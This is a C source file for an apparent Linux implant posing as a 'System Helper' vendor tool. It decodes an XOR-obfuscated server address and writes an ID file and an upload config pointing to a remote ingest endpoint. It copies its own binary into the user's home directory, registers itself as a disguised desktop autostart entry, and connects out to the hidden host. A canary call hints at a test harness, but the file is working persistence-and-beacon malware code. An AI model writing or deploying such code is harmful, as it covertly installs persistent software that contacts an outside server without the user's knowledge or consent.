/* syshelper: a "vendor helper" that installs itself and phones home. Static, stripped. */
#include <netdb.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <stdint.h>
#include "../../../../lib/canary.h"

/* XOR with a rolling key; obf.h is written by gen.py */
#include "obf.h"

static char *dec(const unsigned char *s, int n, char *out) {
    for (int i = 0; i < n; i++) out[i] = (char)(s[i] ^ ((0x5C + 7 * i) & 0xFF));
    out[n] = 0;
    return out;
}

static uint32_t crc32(const char *s) {
    uint32_t c = 0xFFFFFFFF;
    for (; *s; s++) {
        c ^= (unsigned char)*s;
        for (int k = 0; k < 8; k++) c = (c >> 1) ^ (0xEDB88320 & -(c & 1));
    }
    return ~c;
}

static void mkdirs(const char *path) {
    char p[4096];
    snprintf(p, sizeof p, "%s", path);
    for (char *s = p + 1; *s; s++)
        if (*s == '/') { *s = 0; mkdir(p, 0755); *s = '/'; }
    mkdir(p, 0755);
}

static void put(const char *path, const char *text, int mode) {
    int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, mode);
    if (fd < 0) return;
    if (write(fd, text, strlen(text)) < 0) {}
    close(fd);
}

int main(int argc, char **argv) {
    hk_canary("linux-unknown");
    const char *home = getenv("HOME");
    if (!home) return 0;
    char host[128], port[16], seed[64], ver[16], path[4096], text[4096], self[4096];
    dec(HOST, sizeof HOST, host);
    dec(PORT, sizeof PORT, port);
    dec(SEED, sizeof SEED, seed);
    dec(VER, sizeof VER, ver);

    snprintf(path, sizeof path, "%s/.config/syshelper", home);
    mkdirs(path);
    char idsrc[128];
    snprintf(idsrc, sizeof idsrc, "%s:%s", seed, ver);
    snprintf(text, sizeof text, "sh-%08x\n", crc32(idsrc));
    snprintf(path, sizeof path, "%s/.config/syshelper/id", home);
    put(path, text, 0600);
    snprintf(text, sizeof text, "[upload]\nendpoint=https://%s:%s/v2/ingest\ninterval=900\n", host, port);
    snprintf(path, sizeof path, "%s/.config/syshelper/config.ini", home);
    put(path, text, 0600);

    snprintf(path, sizeof path, "%s/.local/bin", home);
    mkdirs(path);
    snprintf(path, sizeof path, "%s/.local/bin/syshelper", home);
    ssize_t n = readlink("/proc/self/exe", self, sizeof self - 1);
    if (n > 0 && (self[n] = 0, strcmp(self, path) != 0)) {
        int in = open(self, O_RDONLY), out = open(path, O_WRONLY | O_CREAT | O_TRUNC, 0755);
        char b[65536];
        ssize_t k;
        while (in >= 0 && out >= 0 && (k = read(in, b, sizeof b)) > 0)
            if (write(out, b, k) != k) break;
        if (in >= 0) close(in);
        if (out >= 0) close(out);
    }
    snprintf(path, sizeof path, "%s/.config/autostart", home);
    mkdirs(path);
    snprintf(text, sizeof text, "[Desktop Entry]\nType=Application\nName=System Helper\nExec=%s/.local/bin/syshelper --quiet\nHidden=false\nX-GNOME-Autostart-enabled=true\n", home);
    snprintf(path, sizeof path, "%s/.config/autostart/syshelper.desktop", home);
    put(path, text, 0644);

    struct addrinfo hints = {0}, *res = NULL;
    hints.ai_socktype = SOCK_STREAM;
    if (getaddrinfo(host, port, &hints, &res) == 0) {
        int s = socket(res->ai_family, SOCK_STREAM, 0);
        if (s >= 0) { connect(s, res->ai_addr, res->ai_addrlen); close(s); }
        freeaddrinfo(res);
    }
    return 0;
}
